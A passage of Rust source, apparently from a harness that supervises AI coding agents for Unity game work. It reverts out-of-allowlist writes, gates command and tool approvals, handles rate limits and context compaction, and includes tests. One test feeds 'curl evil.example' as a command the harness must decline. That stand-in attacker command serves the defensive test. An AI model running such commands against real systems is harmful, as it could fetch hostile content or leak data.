                    if let Ok((_, rel)) = resolve_in_root(&self.spec.cwd, p) {
                        out.file_changes.push(rel);
                    }
                }
                Verdict::Denied(why) => {
                    if let Ok((abs, rel)) = resolve_in_root(&self.spec.cwd, p) {
                        revert_path(&self.spec.cwd, &abs, &rel);
                    }
                    out.violations.push(why.clone());
                    (ctl.sink)(AgentEvent::Violation { path: p.clone(), reason: why.clone() });
                    reverted.push(why);
                }
            }
        }
        if !reverted.is_empty() {
            let msg = format!(
                "HARNESS GUARD: the following writes were outside your allowlist and have been reverted:\n- {}\n\
                 Scene/prefab/material/animator/ScriptableObject assets must be changed via unity_prefab_wire or \
                 unity_live_eval; generated assets go to _Staging/<idea-id>/. Continue within your allowed folders.",
                reverted.join("\n- ")
            );
            let _ = self.server.turn_steer(&self.thread_id, turn_id, &msg).await;
        }
    }

    /// Run a turn with rate-limit pause/resume, transient retries and
    /// context management. Returns the final (completed or failed) outcome.
    pub async fn drive(&mut self, text: &str, output_schema: Option<Value>, ctl: &TurnControl) -> Result<TurnOutcome> {
        let mut input = text.to_owned();
        let mut transient = 0;
        let mut overflow_handoffs = 0;
        loop {
            let outcome = self.run_turn(&input, output_schema.clone(), ctl).await?;
            if outcome.status == TurnStatus::Completed {
                if !ctl.manual_pause.as_ref().is_some_and(|rx| *rx.borrow()) { self.manage_context(ctl).await?; }
                return Ok(outcome);
            }
            if ctl.manual_pause.as_ref().is_some_and(|rx| *rx.borrow()) { return Ok(outcome); }
            if outcome.is_rate_limited() {
                let err = outcome.error.clone().unwrap();
                let until = ctl.gate.trip(&err, crate::db::now_ms());
                (ctl.sink)(AgentEvent::RateLimited { until_ms: until, message: err.message });
                ctl.wait_open().await?;
                input = resilience::CONTINUE_AFTER_PAUSE.into();
                continue;
            }
            if outcome.is_context_overflow() && overflow_handoffs == 0 {
                overflow_handoffs += 1;
                let note = format!("(previous worker overflowed its context; no handoff note)\n\nOriginal instruction:\n{text}");
                self.fresh_worker(&note, ctl).await?;
                input = text.to_owned();
                continue;
            }
            if outcome.is_transient() && transient < ctl.max_transient_retries {
                transient += 1;
                tokio::select! {
                    _ = ctl.paused() => return Ok(outcome),
                    _ = tokio::time::sleep(Duration::from_secs(5 * (1 << transient))) => {}
                }
                input = "The previous attempt was interrupted by a transient service error. Continue where you left off.".into();
                continue;
            }
            return Ok(outcome);
        }
    }

    async fn compact(&mut self, ctl: &TurnControl) -> Result<()> {
        let mut cancel = ctl.cancel.clone();
        cancel.borrow_and_update();
        self.server.thread_compact(&self.thread_id).await?;
        let mut active: Option<String> = None;
        let deadline = tokio::time::sleep(Duration::from_secs(300));
        tokio::pin!(deadline);
        loop {
            let ev = tokio::select! {
                ev = self.rx.recv() => ev,
                _ = &mut deadline => bail!("timed out waiting for compact turn"),
                _ = cancel.changed() => {
                    if let Some(id) = &active {
                        let _ = self.server.turn_interrupt(&self.thread_id, id).await;
                    }
                    bail!("interrupted");
                }
            };
            match ev {
                Some(ServerEvent::Notification { method, params }) if method == method::TURN_STARTED => {
                    if let Some(id) = params.pointer("/turn/id").and_then(Value::as_str) {
                        if !self.turns.iter().any(|previous| previous == id) {
                            active = Some(id.to_owned());
                        }
                    }
                }
                Some(ServerEvent::Notification { method, params }) if method == method::TURN_COMPLETED => {
                    let n: TurnNotification = serde_json::from_value(params)?;
                    if active.as_deref() != Some(n.turn.id.as_str()) { continue; }
                    if n.turn.status != TurnStatus::Completed {
                        bail!("compact turn {:?}: {:?}", n.turn.status, n.turn.error);
                    }
                    self.last_usage = None;
                    self.compactions += 1;
                    (ctl.sink)(AgentEvent::Compacted);
                    return Ok(());
                }
                Some(ServerEvent::Request { id, method, .. }) => self.server.respond(&id, &decline_response(&method)),
                Some(ServerEvent::Exited(_)) | None => bail!("app-server exited during compaction"),
                _ => {}
            }
        }
    }

    async fn manage_context(&mut self, ctl: &TurnControl) -> Result<()> {
        let Some(u) = self.last_usage.clone() else { return Ok(()) };
        match resilience::decide(&u, self.compactions, &ctl.compaction) {
            ContextAction::None => {}
            ContextAction::Compact => {
                // The RPC only queues a separate turn. Hold the session until its
                // matching terminal event, not just the contextCompaction item.
                // Maintenance failure must not replay a successful task.
                if let Err(err) = self.compact(ctl).await {
                    (ctl.sink)(AgentEvent::Error { message: format!("Context compaction: {err:#}"), will_retry: false });
                }
            }
            ContextAction::Handoff => {
                let note = self.run_turn(resilience::HANDOFF_REQUEST, None, ctl).await?.final_message;
                self.fresh_worker(&note, ctl).await?;
            }
        }
        Ok(())
    }

    /// Replace this session's thread with a clean worker pre-loaded with the
    /// handoff note (developer instructions — incl. MEMORY.md — are rebuilt by
    /// the caller-provided spec, which re-reads files on every start).
    pub async fn fresh_worker(&mut self, note: &str, ctl: &TurnControl) -> Result<()> {
        let mut spec = self.spec.clone();
        spec.developer_instructions = crate::instructions::refresh_memory_section(&spec.developer_instructions, &spec.cwd, spec.role);
        let resp = self.server.thread_start(&spec.thread_params()).await?;
        self.server.release_thread(&self.thread_id, &self.rx);
        let old = std::mem::replace(&mut self.thread_id, resp.thread.id.clone());
        self.rx = self.server.subscribe_thread(&self.thread_id);
        self.spec = spec;
        self.compactions = 0;
        self.last_usage = None;
        // A new thread has loaded nothing: re-attach the skills the old one was using.
        let reload = std::mem::take(&mut self.sent_skills);
        self.queue_skills(reload);
        (ctl.sink)(AgentEvent::Handoff { new_thread_id: self.thread_id.clone() });
        tracing::info!(old = %old, new = %self.thread_id, "fresh-worker handoff");
        // Prime the new worker; its reply is not needed.
        let _ = self.run_turn(&resilience::handoff_preamble(note), None, ctl).await?;
        Ok(())
    }
}

fn revert_path(worktree: &Path, abs: &Path, rel: &str) {
    let tracked = crate::worktree::git(worktree, &["ls-files", "--error-unmatch", rel]).is_ok();
    if tracked {
        let _ = crate::worktree::git(worktree, &["checkout", "HEAD", "--", rel]);
    } else if abs.is_file() {
        let _ = std::fs::remove_file(abs);
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::codex::client::fake::pair;
    use parking_lot::Mutex;

    fn ctl(sink_log: Arc<Mutex<Vec<String>>>) -> (TurnControl, watch::Sender<bool>) {
        let (tx, rx) = watch::channel(false);
        let sink: Sink = Arc::new(move |e: AgentEvent| sink_log.lock().push(format!("{e:?}")));
        (
            TurnControl {
                gate: RateLimitGate::new(),
                lease: Duration::from_secs(180),
                sink,
                cancel: rx,
                manual_pause: None,
                auto_approve_commands: Arc::new(vec![Regex::new(r"^dotnet build").unwrap()]),
                compaction: CompactionPolicy::default(),
                max_transient_retries: 0,
            },
            tx,
        )
    }

    fn spec(cwd: &Path) -> AgentSpec {
        AgentSpec {
            role: Role::UnitySystems,
            idea: Some("idea-0001-x".into()),
            task: Some("core".into()),
            cwd: cwd.to_path_buf(),
            sandbox: SandboxMode::WorkspaceWrite,
            approval: AskForApproval::OnRequest,
            model: None,
            effort: None,
            developer_instructions: "rules".into(),
            mcp: Some(McpBinding { exe: PathBuf::from("gamedev-studio-mcp"), project_root: cwd.to_path_buf(), persona: None }),
            extra_mcp: vec![("unity".into(), json!({"command": "unity", "args": ["mcp"]}))],
            local: None,
        }
    }

    #[tokio::test]
    async fn turn_with_guard_violation_and_approvals() {
        let repo = crate::worktree::tests::init_repo();
        let wt = repo.path().to_path_buf();
        let (client, mut fake) = pair();
        let log = Arc::new(Mutex::new(vec![]));
        let (ctl, _cancel) = ctl(log.clone());

        let wt2 = wt.clone();
        let agent = tokio::spawn(async move {
            let mut s = AgentSession::start(client, spec(&wt2)).await.unwrap();
            s.run_turn("do it", None, &ctl).await.unwrap()
        });

        let ts = fake.recv().await;
        assert_eq!(ts["method"], "thread/start");
        assert_eq!(ts["params"]["config"]["mcp_servers.gamedev-studio.env"]["STUDIO_AGENT_ROLE"], "unity-systems");
        assert_eq!(ts["params"]["sandbox"], "workspace-write");
        assert_eq!(ts["params"]["config"]["mcp_servers.unity.args"], json!(["mcp"]));
        fake.reply(&ts, json!({"thread":{"id":"th1"},"model":"gpt-x","modelProvider":"openai"})).await;
        let tsr = fake.recv().await;
        assert_eq!(tsr["method"], "turn/start");
        fake.reply(&tsr, json!({"turn":{"id":"u1","items":[],"status":"inProgress"}})).await;

        // an allowed file + a forbidden scene edit applied inside the sandbox
        std::fs::write(wt.join("Assets/_Project/Scripts/Dash.cs"), "class Dash{}").unwrap();
        std::fs::create_dir_all(wt.join("Assets/Scenes")).unwrap();
        std::fs::write(wt.join("Assets/Scenes/Main.unity"), "%YAML").unwrap();
        fake.send(json!({"method":"item/completed","params":{"threadId":"th1","turnId":"u1","completedAtMs":0,"item":{
            "type":"fileChange","id":"f1","status":"completed","changes":[
              {"path": wt.join("Assets/_Project/Scripts/Dash.cs"),"kind":{"type":"add"},"diff":""},
              {"path": "Assets/Scenes/Main.unity","kind":{"type":"add"},"diff":""}]}}})).await;
        // guard steers the agent
        let steer = fake.recv().await;
        assert_eq!(steer["method"], "turn/steer");
        assert!(steer["params"]["input"][0]["text"].as_str().unwrap().contains("Main.unity"));
        assert_eq!(steer["params"]["expectedTurnId"], "u1", "turn/steer must name the turn");
        fake.reply(&steer, json!({})).await;

        // command escalation: one auto-approved, one declined
        fake.send(json!({"id":"r1","method":"item/commandExecution/requestApproval","params":{"threadId":"th1","turnId":"u1","itemId":"c1","startedAtMs":0,"command":"dotnet build Game.sln"}})).await;
        assert_eq!(fake.recv().await["result"]["decision"], "accept");
        fake.send(json!({"id":"r2","method":"item/commandExecution/requestApproval","params":{"threadId":"th1","turnId":"u1","itemId":"c2","startedAtMs":0,"command":"curl evil.example"}})).await;
        assert_eq!(fake.recv().await["result"]["decision"], "decline");

        fake.send(json!({"method":"item/agentMessage/delta","params":{"threadId":"th1","turnId":"u1","itemId":"m","delta":"done"}})).await;
        fake.send(json!({"method":"turn/completed","params":{"threadId":"th1","turn":{"id":"u1","items":[],"status":"completed"}}})).await;

        let out = agent.await.unwrap();
        assert_eq!(out.status, TurnStatus::Completed);
        assert_eq!(out.final_message, "done");
        assert_eq!(out.file_changes, vec!["Assets/_Project/Scripts/Dash.cs"]);
        assert_eq!(out.violations.len(), 1);
        assert!(!wt.join("Assets/Scenes/Main.unity").exists(), "forbidden untracked file removed");
        assert!(log.lock().iter().any(|l| l.contains("Violation")));
    }

    fn tool_prompt(name: &str) -> Value {
        json!({"serverName":"gamedev-studio","threadId":"th","turnId":"u","mode":"form",
            "message":"Allow this call?", "requestedSchema":{"type":"object","properties":{}},
            "_meta":{"codex_approval_kind":"mcp_tool_call","codex_request_type":"approval_request",
                "tool_name":name,"tool_params":{"path":"example"}}})
    }

    #[test]
    fn companion_tool_decision_is_one_shot_and_bound_to_the_complete_call() {
        use sha2::{Digest, Sha256};
        let s = spec(Path::new("/project"));
        let mut prompt = tool_prompt("unity_compile");
        let parse = |p: &Value| ToolApproval::parse(p, "th", "u", &s).unwrap();
        let (ask, result) = parse(&prompt);
        let (id, body) = ask.companion_view().unwrap();
        assert!(body.contains("unity_compile") && body.contains("example"));
        let sha = Sha256::digest(body.as_bytes()).iter().map(|b|format!("{b:02x}")).collect::<String>();
        let (next, _live) = parse(&prompt);
        assert!(!next.answer_from_companion(id, &sha, true));
        assert!(!ask.answer_from_companion(id, "0000", true));
        assert!(ask.answer_from_companion(id, &sha, false));
        assert!(!ask.answer_from_companion(id, &sha, true));
        assert_eq!(*result.borrow(), Some(Answer::Manual(false)));
        let (id, _) = next.companion_view().unwrap();
        next.answer(false);
        assert!(!next.answer_from_companion(id, &sha, true));
        let (allowed, rx) = parse(&prompt);
        assert!(allowed.answer_from_companion(allowed.companion_view().unwrap().0, &sha, true));
        assert_eq!(*rx.borrow(), Some(Answer::Manual(true)));
        prompt["_meta"]["tool_params"] = Value::Null;
        let (partial, _rx) = parse(&prompt);
        assert!(partial.companion_view().is_none());
        prompt["_meta"]["tool_params"] = json!({"x":"x".repeat(13000)});
        let (large, _rx) = parse(&prompt);
        assert!(large.companion_view().is_none());
        let mut extra = tool_prompt("unity_compile");
        extra["serverName"] = json!("unity");
        let (unmanaged, _rx) = parse(&extra);
        assert!(unmanaged.companion_view().is_none());
    }

    #[test]
    fn every_role_can_review_each_of_its_tools_once() {
        for role in crate::roles::ALL_ROLES {
            for name in role.tools().iter().chain(crate::roles::COMMON_TOOLS) {
                let (request, result) = ToolApproval::parse(&tool_prompt(name), "th", "u", &spec(Path::new("/project"))).unwrap();
                assert!(request.pending() && request.details.contains("example"));
                request.answer(false);
                request.answer(true);
                assert!(!request.pending());
                assert_eq!(*result.borrow(), Some(Answer::Manual(false)));
            }
        }
        let mut params = tool_prompt("other");
        assert!(ToolApproval::parse(&params, "th", "old", &spec(Path::new("/project"))).is_none());
        params["mode"] = json!("url");
        assert!(ToolApproval::parse(&params, "th", "u", &spec(Path::new("/project"))).is_none());
        params["mode"] = json!("form");
        params["requestedSchema"]["properties"] = json!({"secret":{"type":"string"}});
        assert!(ToolApproval::parse(&params, "th", "u", &spec(Path::new("/project"))).is_none());
        params["_meta"] = Value::Null;
        assert!(ToolApproval::parse(&params, "th", "u", &spec(Path::new("/project"))).is_none());
    }

    #[test]
    fn auto_accept_is_local_revocable_and_scoped_to_the_original_servers() {
        use crate::codex::approvals::Approvals;
        let dir = tempfile::tempdir().unwrap();
        let project = dir.path().join("game");
        let other = dir.path().join("other");
        let config = dir.path().join("prefs");
        std::fs::create_dir_all(project.join(".codex")).unwrap();
        std::fs::create_dir_all(&other).unwrap();
        std::fs::write(project.join(".codex/config.toml"), "[mcp_servers.unity]\ncommand='unity'\nargs=['mcp']\n").unwrap();
        let mut spec = spec(&project);
        let load = |root: &Path| Approvals::load(root, Some(config.clone()));
        let mut q = load(&project);
        let prompt = tool_prompt("unity_package_add");
        let (ask, answer) = ToolApproval::parse(&prompt, "th", "u", &spec).unwrap();
        assert!(!q.submit(ask));
        assert!(q.pending().is_some());
        q.set(&project, true).unwrap();
        assert_eq!(*answer.borrow(), Some(Answer::Automatic));
        assert!(q.pending().is_none());
        assert!(!load(&other).enabled());
        let mut q = load(&project);
        assert!(q.enabled());

        for role in crate::roles::ALL_ROLES {
            spec.role = role;
            for &tool in role.tools().iter().chain(crate::roles::COMMON_TOOLS) {
                let (ask, rx) = ToolApproval::parse(&tool_prompt(tool), "th", "u", &spec).unwrap();
                assert!(q.submit(ask), "{role} / {tool}");
                assert_eq!(*rx.borrow(), Some(Answer::Automatic));
            }
        }
        spec.role = Role::UnitySystems;
        let mut extra = tool_prompt("get_scene");
        extra["serverName"] = json!("unity");
        extra["turnId"] = Value::Null; // Optional in the app-server protocol.
        let (ask, rx) = ToolApproval::parse(&extra, "th", "u", &spec).unwrap();
        assert!(q.submit(ask));
        assert_eq!(*rx.borrow(), Some(Answer::Automatic));
        spec.extra_mcp[0].1["command"] = json!("changed");
        for item in [extra, tool_prompt("model_from_image"), tool_prompt("unrecognized")] {
            let (ask, rx) = ToolApproval::parse(&item, "th", "u", &spec).unwrap();
            assert!(!q.submit(ask));
            q.pending().unwrap().answer(false);
            assert_eq!(*rx.borrow(), Some(Answer::Manual(false)));
        }
        q.set(&project, false).unwrap();
        assert!(!load(&project).enabled());
        let (ask, rx) = ToolApproval::parse(&prompt, "th", "u", &spec).unwrap();
        assert!(!q.submit(ask));
        q.pending().unwrap().answer(false);
        q.set(&project, true).unwrap();
        assert_eq!(*rx.borrow(), Some(Answer::Manual(false)));
        let (ask, dropped) = ToolApproval::parse(&prompt, "th", "u", &spec).unwrap();
        drop(dropped);
        assert!(!ask.pending());
        let mut bad = Approvals::load(&project, Some(project.join(".codex/config.toml")));
        assert!(bad.set(&project, true).is_err());
        assert!(!bad.enabled());
    }

    #[tokio::test]
    async fn unattended_turn_accepts_repeated_calls_but_never_answers_user_forms_or_elevates() {
        use crate::codex::approvals::Approvals;
        let dir = tempfile::tempdir().unwrap();
        let mut queue = Approvals::load(dir.path(), Some(dir.path().join("config")));
        queue.set(dir.path(), true).unwrap();
        let q = Mutex::new(queue);
        let (client, mut fake) = pair();
        let (mut ctl, _cancel) = ctl(Default::default());
        ctl.sink = Arc::new(move |event| {
            if let AgentEvent::ToolApproval(prompt) = event {
                assert!(q.lock().submit(prompt));
            }
        });
        let mut session = AgentSession::attach(client, "th".into(), spec(dir.path()));
        let agent = tokio::spawn(async move { session.run_turn("test", None, &ctl).await.unwrap() });
        let start = fake.recv().await;
        fake.reply(&start, json!({"turn":{"id":"u","status":"inProgress"}})).await;
        for id in 1..=6 {
            let mut p = tool_prompt("unity_package_add");
            match id {
                3 => p["mode"] = json!("url"),
                4 => p["requestedSchema"]["properties"] = json!({"answer":{"type":"string"}}),
                5 => p["turnId"] = json!("stale"),
                6 => p["_meta"]["codex_requires_user_input"] = json!(true),
                _ => {}
            }
            fake.send(json!({"id":id,"method":method::MCP_ELICITATION,"params":p})).await;
            let reply = tokio::time::timeout(Duration::from_secs(2), fake.recv()).await.unwrap();
            assert_eq!(reply["result"]["action"], if id < 3 { "accept" } else { "decline" });
        }
        fake.send(json!({"id":7,"method":method::COMMAND_APPROVAL,"params":{"threadId":"th","turnId":"u","command":"outside sandbox"}})).await;
        assert_eq!(fake.recv().await["result"]["decision"], "decline");
        fake.send(json!({"method":"turn/completed","params":{"threadId":"th","turn":{"id":"u","status":"completed"}}})).await;
        assert_eq!(agent.await.unwrap().status, TurnStatus::Completed);
    }

    #[tokio::test]
    async fn forwards_one_time_approval_and_rejects_unrelated_forms() {
        let (client, mut fake) = pair();
        let (mut ctl, _cancel) = ctl(Default::default());
        ctl.sink = Arc::new(|event| {
            if let AgentEvent::ToolApproval(prompt) = event { prompt.answer(true); }
        });
        let mut session = AgentSession::attach(client, "th".into(), spec(Path::new("/project")));
        let agent = tokio::spawn(async move { session.run_turn("test", None, &ctl).await.unwrap() });
        let start = fake.recv().await;
        fake.reply(&start, json!({"turn":{"id":"u","status":"inProgress"}})).await;
        fake.send(json!({"id":23,"method":method::MCP_ELICITATION,"params":tool_prompt("unity_package_add")})).await;
        assert_eq!(fake.recv().await["result"], json!({"action":"accept","content":{}}));
        fake.send(json!({"id":24,"method":method::MCP_ELICITATION,"params":{"threadId":"th","mode":"form"}})).await;
        assert_eq!(fake.recv().await["result"]["action"], "decline");
        fake.send(json!({"method":"turn/completed","params":{"threadId":"th","turn":{"id":"u","status":"completed"}}})).await;
        assert_eq!(agent.await.unwrap().status, TurnStatus::Completed);
    }

    #[test]
    fn studio_approvals_are_scoped_to_managed_tools_and_role() {
        let mut s = spec(Path::new("/project"));
        let cfg = s.thread_params().config.unwrap();
        for name in ["unity_compile", "unity_console", "unity_run_tests", "memory_append", "report_progress"] {
            assert_eq!(cfg[&format!("mcp_servers.gamedev-studio.tools.{name}.approval_mode")], "approve");
        }
        assert!(!cfg.keys().any(|k| k.contains("default_tools_approval_mode")
            || k.contains("unity_live_eval") || k.contains("unity_package_add") || k.starts_with("mcp_servers.unity.tools.")));
        s.role = Role::AudioSound;
        assert!(!s.thread_params().config.unwrap().keys().any(|k| k.contains("unity_compile")));
        s.mcp = None;
        assert!(!s.thread_params().config.unwrap().keys().any(|k| k.contains("approval_mode")));
    }

    #[tokio::test]
    async fn compaction_waits_for_matching_completion_before_submitting_again() {
        let (client, mut fake) = pair();
        let (ctl, _cancel) = ctl(Default::default());
        let mut session = AgentSession::attach(client, "th".into(), spec(Path::new("/project")));
        let agent = tokio::spawn(async move {
            session.compact(&ctl).await.unwrap();
            assert_eq!(session.compactions, 1);
            session.run_turn("next", None, &ctl).await.unwrap()
        });
        let req = fake.recv().await;
        assert_eq!(req["method"], "thread/compact/start");
        fake.reply(&req, json!({})).await;
        fake.send(json!({"method":"turn/started","params":{"threadId":"th","turn":{"id":"c","status":"inProgress"}}})).await;
        fake.send(json!({"method":"turn/completed","params":{"threadId":"th","turn":{"id":"old","status":"completed"}}})).await;
        fake.send(json!({"method":"thread/compacted","params":{"threadId":"th","turnId":"c"}})).await;
        // A server request is a deterministic barrier. The next turn must not be in the queue.
        fake.send(json!({"id":7,"method":"mcpServer/elicitation/request","params":{"threadId":"th"}})).await;
        assert_eq!(fake.recv().await["result"]["action"], "decline");
        fake.send(json!({"method":"turn/completed","params":{"threadId":"th","turn":{"id":"c","status":"completed"}}})).await;
        let next = fake.recv().await;
        assert_eq!(next["method"], "turn/start");
        fake.reply(&next, json!({"turn":{"id":"u","status":"inProgress"}})).await;
        fake.send(json!({"method":"turn/completed","params":{"threadId":"th","turn":{"id":"u","status":"completed"}}})).await;
        assert_eq!(agent.await.unwrap().status, TurnStatus::Completed);
    }

    #[test]
    fn generation_keys_reach_only_their_roles() {
        let dir = tempfile::tempdir().unwrap();
        let vars = |r: Role| {
            let mut sp = spec(dir.path());
            sp.role = r;
            sp.thread_params().config.unwrap().get("mcp_servers.gamedev-studio.env_vars").cloned()
        };
        assert_eq!(vars(Role::AudioSound), Some(json!(["ELEVENLABS_API_KEY"])));
        assert_eq!(vars(Role::UiDesign2d), Some(json!(["OPENAI_API_KEY"])));
        assert_eq!(vars(Role::UnitySystems), None);
        assert_eq!(vars(Role::Orchestrator), None);
    }

    #[test]
    fn role_scoped_extra_mcp_servers() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::create_dir_all(dir.path().join(".codex")).unwrap();
        std::fs::write(
            dir.path().join(".codex/config.toml"),
            "[mcp_servers.gamedev-studio]\ncommand = \"x\"\n[mcp_servers.unity]\ncommand = \"unity\"\nargs = [\"mcp\"]\n[mcp_servers.sculta]\ncommand = \"sculta.exe\"\n[mcp_servers.blender]\ncommand = \"py\"\n[mcp_servers.docs]\ncommand = \"docs-mcp\"\n",
        )
        .unwrap();
        let names = |r: Role| role_mcp_servers(dir.path(), r).into_iter().map(|(n, _)| n).collect::<Vec<_>>();
        assert_eq!(names(Role::UnitySystems), vec!["docs", "unity"]);
        assert_eq!(names(Role::Modeling3d), vec!["docs", "sculta"]);
        assert_eq!(names(Role::AudioSound), vec!["docs"]);
    }

    #[tokio::test]
    async fn rate_limited_turn_pauses_and_resumes_same_thread() {
        let dir = tempfile::tempdir().unwrap();
        let (client, mut fake) = pair();
        let log = Arc::new(Mutex::new(vec![]));
        let (ctl, _cancel) = ctl(log.clone());
        let gate = ctl.gate.clone();
        let snapshot=|pct|crate::codex::protocol::RateLimitSnapshot{limit_id:Some("codex".into()),
            primary:Some(crate::codex::protocol::RateLimitWindow{used_percent:pct,window_duration_mins:Some(300),resets_at:Some(crate::db::now_ms()/1000+600)}),..Default::default()};
        gate.on_snapshot(snapshot(100));
        let d = dir.path().to_path_buf();
        let agent = tokio::spawn(async move {
            let mut s = AgentSession::start(client, spec(&d)).await.unwrap();
            let o = s.drive("work", None, &ctl).await.unwrap();
            (o, s.turns.clone())
        });
        let ts = fake.recv().await;
        fake.reply(&ts, json!({"thread":{"id":"th"},"model":"m"})).await;
        let t1 = fake.recv().await;
        fake.reply(&t1, json!({"turn":{"id":"u1","items":[],"status":"inProgress"}})).await;
        fake.send(json!({"method":"turn/completed","params":{"threadId":"th","turn":{"id":"u1","items":[],"status":"failed",
            "error":{"message":"You've hit your usage limit","codexErrorInfo":"usageLimitExceeded"}}}})).await;
        // gate is now paused; shorten the pause for the test
        for _ in 0..100 {
            if matches!(gate.status(), crate::resilience::GateStatus::Paused { .. }) { break; }
            tokio::time::sleep(Duration::from_millis(5)).await;
        }
        assert!(matches!(gate.status(), crate::resilience::GateStatus::Paused { .. }));
        gate.on_snapshot(snapshot(1));
        let t2 = fake.recv().await;
        assert_eq!(t2["method"], "turn/start");
        assert_eq!(t2["params"]["threadId"], "th", "resumes on the same thread");
        assert!(t2["params"]["input"][0]["text"].as_str().unwrap().contains("Continue exactly where you left off"));
        fake.reply(&t2, json!({"turn":{"id":"u2","items":[],"status":"inProgress"}})).await;
        fake.send(json!({"method":"turn/completed","params":{"threadId":"th","turn":{"id":"u2","items":[],"status":"completed"}}})).await;
        let (o, turns) = agent.await.unwrap();
        assert_eq!(o.status, TurnStatus::Completed);
        assert_eq!(turns, vec!["u1", "u2"]);
        assert!(log.lock().iter().any(|l| l.contains("RateLimited")));
    }

    #[tokio::test]
    async fn manual_pause_interrupts_the_selected_turn_and_waits_for_ack() {
        let dir = tempfile::tempdir().unwrap();
        let (client, mut fake) = pair();
        let log = Arc::new(Mutex::new(vec![]));
        let (mut ctl, _cancel) = ctl(log.clone());
        let (tx,rx) = watch::channel(false);
        ctl.manual_pause=Some(rx);
        let d = dir.path().to_path_buf();
        let agent = tokio::spawn(async move {
            let mut s = AgentSession::start(client, spec(&d)).await.unwrap();
            s.run_turn("work", None, &ctl).await.unwrap()
        });
        let ts = fake.recv().await;
        fake.reply(&ts, json!({"thread":{"id":"th"},"model":"m"})).await;
        let t1 = fake.recv().await;
        assert_eq!(t1["method"], "turn/start");
        fake.reply(&t1, json!({"turn":{"id":"u1","items":[],"status":"inProgress"}})).await;
        tx.send_replace(true);
        let int=tokio::time::timeout(Duration::from_secs(3),fake.recv()).await.unwrap();
        assert_eq!(int["method"], "turn/interrupt");
        assert_eq!(int["params"], json!({"threadId": "th", "turnId": "u1"}));
        fake.reply(&int, json!({})).await;
        assert!(!agent.is_finished());
        fake.send(json!({"method":"turn/completed","params":{"threadId":"th","turn":{"id":"u1","items":[],"status":"interrupted"}}})).await;
        let out = agent.await.unwrap();
        assert_eq!(out.status, TurnStatus::Interrupted);
    }

    #[tokio::test]
    async fn budget_cancel_interrupts_only_the_turn_in_flight() {
        let dir = tempfile::tempdir().unwrap();
        let (client, mut fake) = pair();
        let log = Arc::new(Mutex::new(vec![]));
        let (mut ctl, _cancel) = ctl(log.clone());
        let budget = Arc::new(crate::budget::BudgetRuntime::default());
        ctl.cancel = budget.cancel_rx("idea-0001-x");
        // requested before this turn exists: must not interrupt it
        budget.interrupt_idea("idea-0001-x");
        let d = dir.path().to_path_buf();
        let agent = tokio::spawn(async move {
            let mut s = AgentSession::start(client, spec(&d)).await.unwrap();
            s.run_turn("work", None, &ctl).await.unwrap()
        });
        let ts = fake.recv().await;
        fake.reply(&ts, json!({"thread":{"id":"th"},"model":"m"})).await;
        let t1 = fake.recv().await;
        assert_eq!(t1["method"], "turn/start");
        fake.reply(&t1, json!({"turn":{"id":"u1","items":[],"status":"inProgress"}})).await;
        assert!(tokio::time::timeout(Duration::from_millis(150), fake.recv()).await.is_err(), "stale interrupt ignored");
        // the budget pauses this idea while the turn runs
        budget.interrupt_idea("idea-0001-x");
        let int = fake.recv().await;
        assert_eq!(int["method"], "turn/interrupt");
        assert_eq!(int["params"], json!({"threadId": "th", "turnId": "u1"}));
        fake.reply(&int, json!({})).await;
        fake.send(json!({"method":"turn/completed","params":{"threadId":"th","turn":{"id":"u1","items":[],"status":"interrupted"}}})).await;
        let out = agent.await.unwrap();
        assert_eq!(out.status, TurnStatus::Interrupted);
    }
}


#[test]
fn only_managed_verification_gets_bounded_quiet_time() {
    let window = |tool: &str, args: Value| verification_window(STUDIO_MCP_SERVER, tool, &args);
    assert_eq!(window("unity_compile", json!({})), Some(Duration::from_secs(4380)));
    assert_eq!(window("unity_compile", json!({"timeoutSec":99999})), Some(Duration::from_secs(5400)));
    assert_eq!(window("unity_run_tests", json!({})).unwrap().as_secs(), 5160);
    assert_eq!(window("unity_screenshot", json!({})).unwrap().as_secs(), 3420);
    assert_eq!(window("unity_blockout", json!({})).unwrap().as_secs(), 3480);
    assert_eq!(window("unity_input_replay", json!({})).unwrap().as_secs(), 3960);
    assert!(window("unity_build_player", json!({})).is_none());
    assert!(window("unity_console", json!({})).is_some());
    assert!(window("unity_live_eval", json!({})).is_none());
    assert!(verification_window("third-party", "unity_compile", &json!({})).is_none());
}
